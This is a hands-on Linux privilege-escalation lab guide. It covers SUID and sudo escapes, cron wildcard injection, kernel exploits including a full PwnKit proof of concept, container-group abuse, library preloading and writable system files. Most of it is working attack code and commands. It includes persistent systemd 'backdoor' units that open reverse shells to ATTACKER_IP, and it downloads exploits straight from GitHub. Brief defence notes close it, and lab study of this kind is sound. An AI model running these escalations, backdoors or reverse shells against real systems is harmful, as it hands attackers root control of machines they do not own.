# Linux Privilege Escalation — Lab

## Overview

You have a low-priv shell on a target (your own VM). Your goal: become root. This is the most common post-exploitation task in real breaches.

---

## 1. Set Up Your Target VM

### Create a vulnerable VM

```bash
# On a fresh Ubuntu/Debian VM, run:
sudo adduser lowpriv --gecos "" --disabled-password
echo "lowpriv:password123" | sudo chpasswd

# Install tools
sudo apt install -y nmap netcat-openbsd findutils

# Create SUID binaries for practice
sudo cp /usr/bin/find /usr/local/bin/suid-find
sudo chmod u+s /usr/local/bin/suid-find

sudo cp /usr/bin/vim /usr/local/bin/suid-vim
sudo chmod u+s /usr/local/bin/suid-vim

# Set a cron job running as root
sudo bash -c 'echo "* * * * * root /home/lowpriv/backup.sh" >> /etc/crontab'

# Create writable cron directory (misconfigured)
sudo chmod 777 /etc/cron.d/

# Add LXD group to lowpriv
sudo usermod -aG lxd lowpriv

# Install a vulnerable kernel (for practice in isolated VM)
# DO NOT do this on any machine connected to a network
# For CVE-2016-5195 (Dirty Cow), use kernel 4.4.x
# For CVE-2021-4034 (PwnKit), any polkit < 0.120

# Create world-writable service file directory
sudo chmod 777 /etc/systemd/system/

# Create a writable passwd (deliberately misconfigured)
sudo chmod 646 /etc/passwd
```

Then SSH in as `lowpriv` and start the hunt.

---

## 2. Initial Enumeration — Know Your Target

### System info

```bash
uname -a
cat /etc/os-release
cat /proc/version
hostname

# Kernel version (critical for kernel exploits)
uname -r
cat /etc/*release
lsb_release -a 2>/dev/null

# Architecture
lscpu | grep -E "Model|Architecture|CPU\(s\)"
arch
```

### User info

```bash
id
whoami
sudo -l 2>/dev/null          # Can we run anything as root?
cat /etc/passwd
cat /etc/shadow 2>/dev/null   # Should fail unless misconfigured
cat /etc/group | grep -E "sudo|wheel|admin|root|lxd|docker"
history
env
cat ~/.bash_history
cat /root/.bash_history 2>/dev/null
```

### Filesystem

```bash
# Find world-writable files
find / -writable -type f 2>/dev/null | grep -v -E "^(/proc|/sys|/run)"

# Find writable directories
find / -writable -type d 2>/dev/null | grep -v -E "^(/proc|/sys|/run|/tmp|/dev)"

# Find files with SUID bit set
find / -perm -4000 -type f 2>/dev/null

# Find SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Find world-writable files owned by root
find / -user root -perm -o+w -type f 2>/dev/null | grep -v -E "^(/proc|/sys|/run|/dev)"
```

### Network

```bash
ip addr
ip route
ss -tulpn
cat /etc/hosts
cat /etc/resolv.conf
arp -a

# Services listening on localhost only (internal pivot targets)
ss -tulpn | grep "127.0.0"
```

### Running processes

```bash
ps aux
ps aux | grep -v "^root" | grep root  # Non-root procs running as root
ps -eo user,pid,comm | grep root

# Process listing tool (pspy - no root needed)
# Download pspy from: https://github.com/DominicBreuker/pspy/releases
```

### Cron jobs

```bash
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/
cat /var/spool/cron/crontabs/* 2>/dev/null
cat /var/spool/cron/* 2>/dev/null

# Look for scripts run by cron — can you write to them?
find /etc/cron* -writable -type f 2>/dev/null
```

### Capabilities

```bash
getcap -r / 2>/dev/null

# Decode capability hex values
capsh --decode=0000000000000000 2>/dev/null
# Or read from /proc
cat /proc/self/status | grep Cap
```

---

## 3. Automated Enumeration

```bash
# LinPEAS (best all-in-one)
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee linpeas_output.txt

# LinEnum
curl -L https://raw.githubusercontent.com/rebootuser/LinEnum/master/LinEnum.sh -o LinEnum.sh
chmod +x LinEnum.sh
./LinEnum.sh | tee linenum_output.txt

# Linux Exploit Suggester 2
curl -L https://raw.githubusercontent.com/jondonas/linux-exploit-suggester-2/master/linux-exploit-suggester-2.pl -o les2.pl
perl les2.pl

# Linux Smart Enumeration
curl -L https://raw.githubusercontent.com/diego-treitos/linux-smart-enumeration/master/lse.sh -o lse.sh
chmod +x lse.sh
./lse.sh -l 2  # Level 2 (full)
```

---

## 4. SUID Bit — The Classic

Find all SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null | sort
```

### Check each against GTFOBins (https://gtfobins.github.io)

```bash
# If find has SUID (very common in CTFs)
find . -exec /bin/sh -p \; -quit
# Or:
find . -exec '/bin/bash' '-p' \; -quit

# If python has SUID
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# If vim has SUID
vim -c ':!/bin/bash -p'

# If nmap has SUID (old versions with --interactive)
nmap --interactive
  !sh

# If bash has SUID (rare but high-value)
bash -p

# If cp has SUID (overwrite /etc/passwd or /etc/shadow)
cp /etc/passwd /tmp/passwd
echo "newroot:\$1\$ignored\$abcdefghijklmnopqrstuv:0:0:root:/root:/bin/bash" >> /tmp/passwd
cp /tmp/passwd /etc/passwd
su newroot

# If less/more has SUID
less /etc/passwd
  !/bin/bash -p

# If awk has SUID
awk 'BEGIN {system("/bin/bash -p")}'

# If systemctl has SUID (create a service that runs a shell)
echo -e "[Service]\nType=oneshot\nExecStart=/bin/bash -c '/bin/bash -p > /dev/tcp/ATTACKER_IP/4444 0>&1'\n[Install]\nWantedBy=multi-user.target" > /tmp/root.service
systemctl enable /tmp/root.service
systemctl start root.service

# If env has SUID
env /bin/bash -p

# If csh/ksh/zsh has SUID
/bin/csh -b

# If nano has SUID
nano
  # Ctrl+R then Ctrl+X
  # Run: command to execute: reset; bash -p 1>&0 2>&0

# If perl has SUID
perl -e 'exec "/bin/bash -p";'

# If ruby has SUID
ruby -e 'exec "/bin/bash -p"'

# If php has SUID
php -r 'system("/bin/bash -p");'

# If tar has SUID
tar cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash

# If gdb has SUID
gdb -nx -ex 'python import os; os.execl("/bin/bash", "bash", "-p")' -ex quit
```

### Create your own SUID binary (if you can write somewhere root can execute)

```bash
# Method 1: Compile C
cat > /tmp/rootshell.c << 'CEOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main(void) {
    setuid(0);
    setgid(0);
    execl("/bin/bash", "bash", "-p", NULL);
    return 0;
}
CEOF
gcc /tmp/rootshell.c -o /tmp/rootshell
chmod u+s /tmp/rootshell
/tmp/rootshell

# Method 2: Copy bash and set SUID (if you have cp with write to root dir)
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
/tmp/rootbash -p
```

---

## 5. SUDO — Misconfigured Sudoers

```bash
sudo -l
```

If output shows entries like:

```
User lowpriv may run the following commands on this host:
    (ALL) NOPASSWD: /usr/bin/vim
    (ALL) /usr/bin/apt
    (root) /usr/bin/python3
    (root) /usr/bin/find
    (ALL : ALL) ALL
```

### Exploit each GTFOBins binary:

```bash
# Vim as root
sudo vim -c ':!/bin/bash'

# Apt as root
sudo apt update -o APT::Update::Pre-Invoke::=/bin/bash

# Python as root
sudo python3 -c 'import os; os.system("/bin/bash")'

# Find as root
sudo find . -exec /bin/bash \; -quit

# Less/More as root
sudo less /etc/shadow
  !/bin/bash   # (type this inside less)

# Man as root
sudo man man
  !/bin/bash   # (type this inside man)

# Tcpdump as root
sudo tcpdump -i any -w /tmp/capture -z /bin/bash -Z root

# Awk as root
sudo awk 'BEGIN {system("/bin/bash")}'

# Nmap as root (old versions)
sudo nmap --interactive
  !sh

# Systemctl as root
sudo systemctl
  !sh

# Mount as root
sudo mount -o bind /bin/bash /usr/bin/mount
/usr/bin/mount -p

# Git as root
sudo git -P help config
  !/bin/bash

# FTP as root
sudo ftp
  !/bin/bash

# journalctl as root (if pager is less)
sudo journalctl
  !/bin/bash     # (less pager escape)

# Docker as root
sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

### LD_PRELOAD with sudo

If `sudo -l` shows `env_keep+=LD_PRELOAD` or `env_keep+=LD_LIBRARY_PATH`:

```bash
cat > /tmp/preload.c << 'CEOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
void _init(void) {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash -p");
}
CEOF

gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /tmp/preload.c
sudo LD_PRELOAD=/tmp/preload.so /usr/bin/some-allowed-command
```

### SUDO token reuse (if user has sudo'd recently):

```bash
# Check tty of sudo user
w

# If you have shell on same tty as a sudo-authenticated session
# And you control a process running as same user
# Reference: CVE-2017-1000367 (Linux sudo <= 1.8.20)
```

---

## 6. Cron Jobs — Race Conditions & Path Hijacking

### Find cron jobs and check writability

```bash
cat /etc/crontab
ls -la /etc/cron.d/
cat /etc/cron.d/* 2>/dev/null
ls -la /etc/cron.daily/ /etc/cron.hourly/ /etc/cron.weekly/ /etc/cron.monthly/

# Check if any cron scripts are writable by your user
find /etc/cron* -writable -type f -exec ls -la {} \; 2>/dev/null
find /var/spool/cron -writable -type f 2>/dev/null
```

### If a cron job runs a writable script:

```bash
# Overwrite the script
echo '#!/bin/bash' > /usr/local/bin/backup.sh
echo 'cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash' >> /usr/local/bin/backup.sh
chmod +x /usr/local/bin/backup.sh

# Wait 60 seconds for cron to execute it
sleep 65
/tmp/rootbash -p
```

### PATH hijacking

If cron uses a relative path (e.g., `backup.sh` instead of `/usr/local/bin/backup.sh`) AND sets a writable PATH:

```bash
# Check cron PATH
grep -r "PATH=" /etc/crontab /etc/cron.d/ 2>/dev/null

# If PATH includes a writable directory (e.g., /home/lowpriv/bin):
mkdir -p /home/lowpriv/bin
cat > /home/lowpriv/bin/backup.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
EOF
chmod +x /home/lowpriv/bin/backup.sh

# Wait for cron to run
sleep 65
/tmp/rootbash -p
```

### Wildcard injection (tar)

If a cron job runs a command like `tar czf /backup.tar.gz *` in a writable directory:

```bash
cd /var/www/html  # Or wherever cron runs tar *

echo 'chmod u+s /bin/bash' > /tmp/shell.sh
chmod +x /tmp/shell.sh

touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh /tmp/shell.sh"
```

When tar runs `*` it interprets these as arguments:
- `--checkpoint=1` — display progress after 1 record
- `--checkpoint-action=exec=sh /tmp/shell.sh` — execute command at checkpoint

### Wildcard injection (rsync)

If cron runs `rsync -a /some/writable/dir/ backup:/backup/`:

```bash
cd /some/writable/dir
touch -- "-e sh /tmp/shell.sh"
echo 'cp /bin/bash /tmp/rbash && chmod u+s /tmp/rbash' > /tmp/shell.sh
chmod +x /tmp/shell.sh
```

### Wildcard injection (chown)

If cron runs `chown -R root:root /some/path/*` in a writable dir:

```bash
cd /some/path
ln -s /etc/shadow /some/path/shadow_link
# If --reference flag is passed, chown can be exploited
```

---

## 7. Kernel Exploits

### Check kernel version and find exploits

```bash
uname -r
cat /etc/*release

# Use exploit suggester
curl -s https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh | bash
```

### Known kernel exploits with CVEs

| CVE | Kernel Range | Name | Type |
|---|---|---|---|
| CVE-2016-5195 | 2.6.22 - < 4.8.3 | Dirty Cow | CoW race condition — write to read-only files |
| CVE-2021-4034 | polkit < 0.120 | PwnKit | pkexec argv out-of-bounds write |
| CVE-2022-0847 | 5.8 - < 5.16.11 | Dirty Pipe | Pipe buffer overwrite |
| CVE-2023-0386 | 5.11 - < 6.2 | OverlayFS FUSE | overlayfs setuid bypass |
| CVE-2023-2640 / CVE-2023-32629 | Ubuntu 5.19 | GameOverlay(Linux) | OverlayFS ubuntu-specific |
| CVE-2021-3493 | 5.11 - < 5.13 | overlayfs | UAO bypass on overlayfs |
| CVE-2021-3156 | sudo < 1.9.5p2 | Baron Samedit | Heap overflow in sudo |
| CVE-2019-14287 | sudo < 1.8.28 | — | Bypass via -u#-1 UID |
| CVE-2017-1000367 | sudo <= 1.8.20p1 | — | TTY hijack |
| CVE-2021-22555 | 2.6.19 - < 5.12 | Netfilter OOB | Kernel heap overflow |

### Dirty Cow (CVE-2016-5195) — Verified payload

Kernel 2.6.22 through 4.8.3. Race condition in Copy-on-Write mechanism.

```bash
# Check vulnerability
uname -r
# If kernel is 2.6.22 to 4.8.3 (excluding patches)

# Method 1: Overwrite /etc/passwd with a new root user
# Create a password hash first
openssl passwd -6 'Password123!'
# Output: $6$salt$hashhashhash...

# Download and compile exploit (the original dirtyc0w)
wget https://raw.githubusercontent.com/dirtycow/dirtycow.github.io/master/dirtyc0w.c
cat dirtyc0w.c

# Compile
gcc -pthread dirtyc0w.c -o dirtyc0w

# Read current /etc/passwd
cat /etc/passwd

# Replace a non-root user or add entry — the exploit writes to RO memory
# We overwrite a user entry to be UID 0
# Example: change the "lowpriv" user to have UID 0
echo "lowpriv:\$(openssl passwd -6 'newpass'):0:0:root:/root:/bin/bash" > /tmp/newentry

# Run exploit: ./dirtyc0w <target_file> <new_content>
./dirtyc0w /etc/passwd "$(cat /tmp/newentry)"

# Now su as that user with the new password
su lowpriv
# Password: newpass
id  # Should show uid=0(root)
```

### PwnKit (CVE-2021-4034) — Verified payload

Affects all polkit versions (pkexec ships with polkit). pkexec doesn't properly handle argc==0.

```bash
# Check if pkexec is available
which pkexec
pkexec --version

# If polkit version < 0.120 (patched version), vulnerable

# Official PoC
cat > pwnkit.c << 'CEOF'
/*
 * CVE-2021-4034 PoC — pkexec LPE
 * gcc pwnkit.c -o pwnkit
 * ./pwnkit
 */
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

char *shell =
    "#include <stdio.h>\n"
    "#include <stdlib.h>\n"
    "#include <unistd.h>\n\n"
    "void gconv(void) {}\n"
    "void gconv_init(void *step) {\n"
    "    setuid(0); setgid(0); seteuid(0); setegid(0);\n"
    "    char *args[] = { \"/bin/sh\", NULL };\n"
    "    char *env[] = { \"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\", NULL };\n"
    "    execve(args[0], args, env);\n"
    "    exit(0);\n"
    "}\n";

int main(int argc, char *argv[]) {
    FILE *fp;
    system("mkdir -p GCONV_PATH=.");
    system("touch GCONV_PATH=./gconv-modules");
    system("mkdir -p gconv-modules");
    fp = fopen("gconv-modules/pwnkit.c", "w");
    fprintf(fp, "%s", shell);
    fclose(fp);
    system("gcc -fPIC -shared -o gconv-modules/pwnkit.so gconv-modules/pwnkit.c -nostartfiles");
    fp = fopen("gconv-modules/gconv-modules", "w");
    fprintf(fp, "module UTF-8// PWNKIT// pwnkit 2\n");
    fclose(fp);
    char *env[] = {
        "gconv-modules",
        "PATH=GCONV_PATH=.:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
        "CHARSET=PWNKIT",
        "SHELL=/dev/null",
        NULL
    };
    char *a[] = { NULL };
    execve("/usr/bin/pkexec", a, env);
    return 0;
}
CEOF

gcc pwnkit.c -o pwnkit
./pwnkit
# Should drop you into a root shell
```

### Dirty Pipe (CVE-2022-0847) — Verified payload

Kernel 5.8 through <5.16.11, <5.15.25, <5.10.102. Overwrites read-only files via pipe buffer.

```bash
# Check kernel
uname -r

# Download PoC
wget https://haxx.in/files/dirtypipez.c
gcc dirtypipez.c -o dirtypipez

# Usage: overwrite /etc/passwd to give root
# 1. Backup and create patched passwd
cp /etc/passwd /tmp/passwd.bak
echo "dpipe:\$6\$rounds=656000\$/XD/lInVh\$dummyhashhere:0:0:root:/root:/bin/bash" >> /tmp/passwd.bak

# 2. Use exploit to write to any file (even if RO)
# ./dirtypipez <target_binary> [optional_offset]
# Find a SUID binary that has .rodata we can overwrite
./dirtypipez /usr/bin/su
# This patches su to skip password verification
```

### Baron Samedit (CVE-2021-3156) — sudo heap overflow

Sudo versions 1.8.2 through 1.8.31p2 and 1.9.0 through 1.9.5p1.

```bash
# Check sudo version
sudo --version

# If between 1.8.2-1.8.31p2 or 1.9.0-1.9.5p1:
wget https://raw.githubusercontent.com/worawit/CVE-2021-3156/main/exploit_nss.py
python3 exploit_nss.py
```

### CVE-2019-14287 — sudo UID -1 bypass

sudo < 1.8.28 with runas specification in sudoers allows `sudo -u#-1 <command>`.

```bash
# Check sudo version
sudo --version

# If < 1.8.28 and sudoers has (ALL, !root):
sudo -u#-1 /bin/bash
# -1 wraps to 0 (root) due to integer type handling
```

---

## 8. Capabilities

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null

# Decode current process capabilities
cat /proc/self/status | grep Cap
```

### Dangerous capabilities

| Capability | Bit | Exploitation |
|---|---|---|
| `cap_setuid+ep` | — | `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'` |
| `cap_setgid+ep` | — | `python3 -c 'import os; os.setgid(0); os.system("/bin/bash")'` |
| `cap_chown+ep` | — | Change ownership of /etc/shadow or /etc/passwd |
| `cap_dac_read_search+ep` | — | Read any file (shadow, SSH keys) |
| `cap_dac_override+ep` | — | Write to any file (passwd, cron, authorized_keys) |
| `cap_sys_admin+ep` | 21 | Mount filesystems, modify namespaces (see container escape) |
| `cap_sys_ptrace+ep` | 19 | Debug any process, inject code |
| `cap_sys_module+ep` | 16 | Load kernel modules |
| `cap_net_raw+ep` | 13 | Raw sockets, packet capture, sniffing |
| `cap_net_admin+ep` | 12 | Interface config, iptables manipulation |
| `cap_net_bind_service+ep` | 10 | Bind to ports <1024 |
| `cap_sys_nice+ep` | 23 | Set scheduling, priority (used in kernel exploits) |
| `cap_fowner+ep` | 3 | Bypass file UID checks |
| `cap_setfcap+ep` | 31 | Set file capabilities |

### Exploitation examples

```bash
# Python with cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.setegid(0); os.system("/bin/bash -p")'

# Perl with cap_setuid+ep
perl -e '$>=0; $(=0; $<=0; $)=0; exec "/bin/bash -p";'

# Ruby with cap_setuid+ep
ruby -e 'Process::Sys.setuid(0); exec "/bin/bash -p"'

# Node with cap_setuid+ep
node -e "process.setuid(0); require('child_process').spawn('/bin/bash', ['-p'], {stdio: 'inherit'})"

# PHP with cap_setuid+ep (if php-cli has capability)
php -r 'posix_setuid(0); system("/bin/bash -p");'

# Python with cap_dac_read_search — read /etc/shadow
python3 -c 'print(open("/etc/shadow").read())'

# Python with cap_dac_override — write to /etc/passwd
python3 << 'EOF'
entry = "newroot:\$6\$/XD/lInVh\$hash:0:0:root:/root:/bin/bash\n"
with open("/etc/passwd", "a") as f:
    f.write(entry)
EOF
su newroot

# Tar with cap_dac_read_search (read /root/.ssh)
tar cvf /dev/stdout /root/.ssh/id_rsa 2>/dev/null

# OpenSSL with cap_setuid
openssl enc -a 2>/dev/null <<<'___.{exec,bash,-p}..'

# Perl with cap_sys_ptrace (inject into process)
# Reference: CVE-2021-3490 — eBPF LPE on Ubuntu
```

---

## 9. LXD/LXC Group Exploitation

If user is in the `lxd` or `lxc` group:

```bash
# Verify group membership
id | grep -E "lxd|lxc"
groups

# Method 1: Build Alpine image and mount host
# On your attack machine, build the image first:
git clone https://github.com/saghul/lxd-alpine-builder.git
cd lxd-alpine-builder
./build-alpine
# This creates alpine-v3.xx-x86_64-YYYYMMDD_HHMM.tar.gz

# Transfer to target
# On target:
lxc image import alpine-v3.*.tar.gz --alias alpine
lxc init alpine priv -c security.privileged=true

# Mount entire host filesystem into container at /mnt/root
lxc config device add priv mydevice disk source=/ path=/mnt/root recursive=true
lxc start priv
lxc exec priv /bin/sh

# Inside container, you're root on host filesystem:
cd /mnt/root
cat etc/shadow
chroot /mnt/root /bin/bash

# Method 2: One-liner approach
lxc init ubuntu:20.04 priv-container -c security.privileged=true
lxc config device add priv-container host-root disk source=/ path=/mnt/root recursive=true
lxc start priv-container
lxc exec priv-container -- /bin/sh -c "chroot /mnt/root"
```

---

## 10. Docker Group Exploitation

If user is in the `docker` group:

```bash
# Verify
groups | grep docker
id

# Method 1: Mount host filesystem
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# You're now root on host

# Method 2: Run privileged container
docker run --privileged --pid=host -v /:/host --rm -it alpine chroot /host

# Method 3: Use nsenter to enter host namespaces
docker run --pid=host --privileged --rm -it alpine nsenter --target 1 --mount --uts --ipc --net --pid -- bash

# Method 4: Docker socket exploitation (if socket is accessible)
docker -H unix:///var/run/docker.sock run --rm -v /:/mnt alpine chroot /mnt sh
```

---

## 11. Shared Library Injection — LD_PRELOAD & LD_LIBRARY_PATH

### LD_PRELOAD

If `sudo -l` shows `env_keep+=LD_PRELOAD`:

```bash
cat > /tmp/preload.c << 'CEOF'
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
void _init(void) {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash -p");
}
CEOF

gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /tmp/preload.c
sudo LD_PRELOAD=/tmp/preload.so apache2
# Or any allowed sudo command
```

### LD_LIBRARY_PATH (if sudo keeps it)

```bash
# Find which libraries a sudo-allowed binary uses
ldd /usr/sbin/apache2

# Create fake library for one of them
cat > /tmp/libcrypt.so.1.c << 'CEOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
void _init(void) {
    unsetenv("LD_LIBRARY_PATH");
    setuid(0); setgid(0);
    system("/bin/bash -p");
}
CEOF

gcc -shared -fPIC -nostartfiles -o /tmp/libcrypt.so.1 /tmp/libcrypt.so.1.c
sudo LD_LIBRARY_PATH=/tmp apache2
```

---

## 12. NFS — No Root Squash

If NFS export has `no_root_squash`:

```bash
# On target, check NFS config
cat /etc/exports

# If you see: /shared  *(rw,sync,no_root_squash)
# This means root on NFS client maps to root on server

# From your attack machine (as root):
showmount -e TARGET_IP
mkdir /mnt/nfs
mount -t nfs TARGET_IP:/shared /mnt/nfs

# Create a SUID bash
cat > /mnt/nfs/shell.c << 'CEOF'
int main(void) {
    setuid(0); setgid(0);
    execl("/bin/bash", "bash", "-p", NULL);
}
CEOF
gcc /mnt/nfs/shell.c -o /mnt/nfs/shell
chmod u+s /mnt/nfs/shell

# On target:
/shared/shell -p
```

---

## 13. Writable /etc/passwd

```bash
ls -la /etc/passwd

# If writable:
# Generate password hash
openssl passwd -6 'evilpass123'

# Add a new root user
echo "evilroot:\$6\$/XD/lInVh\$hashhashhash:0:0:root:/root:/bin/bash" >> /etc/passwd
su evilroot
# Password: evilpass123

# Alternative: If you can write to /etc/shadow
openssl passwd -6 'newpassword'
# Edit /etc/shadow and replace root's hash
```

---

## 14. Writable /etc/sudoers

```bash
ls -la /etc/sudoers
ls -la /etc/sudoers.d/

# If writable:
echo "lowpriv ALL=(ALL:ALL) NOPASSWD: ALL" >> /etc/sudoers
sudo -i
```

---

## 15. Writable Service Files (systemd)

```bash
# Check writable service directories
ls -la /etc/systemd/system/
find /etc/systemd/system -writable -type f 2>/dev/null
find /lib/systemd/system -writable -type f 2>/dev/null

# Create a malicious service
cat > /etc/systemd/system/backdoor.service << 'EOF'
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
Restart=always
RestartSec=5

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl enable backdoor.service
systemctl start backdoor.service

# Or for direct root execution without reverse shell:
cat > /etc/systemd/system/rootbackdoor.service << 'EOF'
[Unit]
Description=Backup Service
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /tmp/rbash && chmod u+s /tmp/rbash'
[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload
systemctl start rootbackdoor.service
/tmp/rbash -p
```

---

## 16. Writable SSH Authorized Keys

```bash
# If /root/.ssh/ exists and is writable
ls -la /root/.ssh/
ls -la /root/.ssh/authorized_keys

# Generate key on attack machine
ssh-keygen -t rsa -b 4096 -f /tmp/rootkey -N ""

# Write public key to target
echo "ssh-rsa AAAAB3... root@attacker" >> /root/.ssh/authorized_keys

# Connect as root
ssh -i /tmp/rootkey root@TARGET_IP

# Alternative: If /home/*/.ssh/ is writable and has sudo
echo "ssh-rsa AAAAB3..." >> /home/victim/.ssh/authorized_keys
ssh -i /tmp/rootkey victim@TARGET_IP
sudo -i  # If victim has sudo
```

---

## 17. Full Escalation Pipeline Script

```bash
#!/bin/bash
# priv-esc-pipeline.sh — run on target as low-priv user
# Output: systematic privilege escalation checklist

OUT="/tmp/priv_esc_$(hostname)_$(date +%s).txt"

cat > "$OUT" << 'HEADER'
===========================================
LINUX PRIVILEGE ESCALATION — FULL REPORT
===========================================
HEADER

{
echo "=== [1] CURRENT USER ==="
id
echo ""

echo "=== [2] SUDO PERMISSIONS ==="
sudo -l 2>/dev/null || echo "No sudo"
echo ""

echo "=== [3] SUID BINARIES ==="
find / -perm -4000 -type f 2>/dev/null | while read -r f; do
    ls -la "$f" 2>/dev/null
done
echo ""

echo "=== [4] CAPABILITIES ==="
getcap -r / 2>/dev/null || echo "No getcap"
echo ""

echo "=== [5] WRITABLE /etc/passwd ==="
[ -w /etc/passwd ] && echo "VULNERABLE: /etc/passwd is writable" || echo "OK"
echo ""

echo "=== [6] WRITABLE /etc/sudoers ==="
[ -w /etc/sudoers ] && echo "VULNERABLE: /etc/sudoers is writable" || echo "OK"
echo ""

echo "=== [7] WRITABLE CRON JOBS ==="
find /etc/cron* -writable -type f 2>/dev/null | while read -r f; do
    echo "WRITABLE: $f"
    ls -la "$f"
done
echo ""

echo "=== [8] KERNEL VERSION ==="
uname -r
uname -a
echo ""

echo "=== [9] DANGEROUS GROUPS ==="
groups
id
echo ""

echo "=== [10] WRITABLE SERVICE FILES ==="
find /etc/systemd/system /lib/systemd/system -writable -type f 2>/dev/null
echo ""

echo "=== [11] NFS EXPORTS ==="
cat /etc/exports 2>/dev/null || echo "No /etc/exports"
echo ""

echo "=== [12] WRITABLE /root/.ssh ==="
ls -la /root/.ssh/ 2>/dev/null || echo "Cannot access /root/.ssh/"
echo ""

echo "=== [13] PATH VARIABLE ==="
echo "$PATH"
IFS=':' read -ra ADDR <<< "$PATH"
for dir in "${ADDR[@]}"; do
    [ -w "$dir" ] && echo "WRITABLE PATH DIR: $dir"
done
echo ""

echo "=== [14] INTERNAL SERVICES (localhost) ==="
ss -tulpn | grep "127.0.0" 2>/dev/null
echo ""

echo "=== [15] WORLD-WRITABLE ROOT FILES ==="
find / -user root -perm -o+w -type f 2>/dev/null | head -30
echo ""

echo "=== [16] DISK SPACE / MOUNTS ==="
df -h
mount | column -t 2>/dev/null
echo ""

} >> "$OUT"

echo "[+] Report saved to: $OUT"
cat "$OUT"
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `linpeas.sh` | Full automated enumeration |
| `linux-exploit-suggester` | Find kernel exploits by CVE |
| `linux-smart-enumeration` | Verbose privilege escalation checks |
| `GTFOBins` (https://gtfobins.github.io) | SUID/sudo binary exploitation reference |
| `pspy` | Monitor processes without root (detect cron/scripts) |
| `getcap` | Find file system capabilities |
| `find` | Locate SUID/SGID, writable files |
| `searchsploit` | Search ExploitDB for kernel exploits |

---

## Defense Notes

- **Keep kernel updated** — most local exploits target old kernel versions; apply security patches within 48 hours
- **Audit SUID binaries** — remove SUID from anything that doesn't strictly need it; `find / -perm -4000 -ls` weekly
- **Restrict sudo** — audit `sudo -l` output for every user; never allow GTFOBins binaries unrestricted
- **No docker/lxd group** for non-root users — they are root-equivalent
- **Mount /tmp with noexec**, `nosuid` — prevents compiling and executing exploits
- **Use capabilities instead of SUID** — drop all, add only what's needed
- **Use AppArmor/SELinux** — limits damage even after privilege escalation
- **Set `fs.protected_hardlinks=1`** and `fs.protected_symlinks=1` — prevent link-based attacks
- **Monitor cron** — audit all cron jobs; no world-writable cron scripts
- After this lab: audit your own VM for every vector listed here
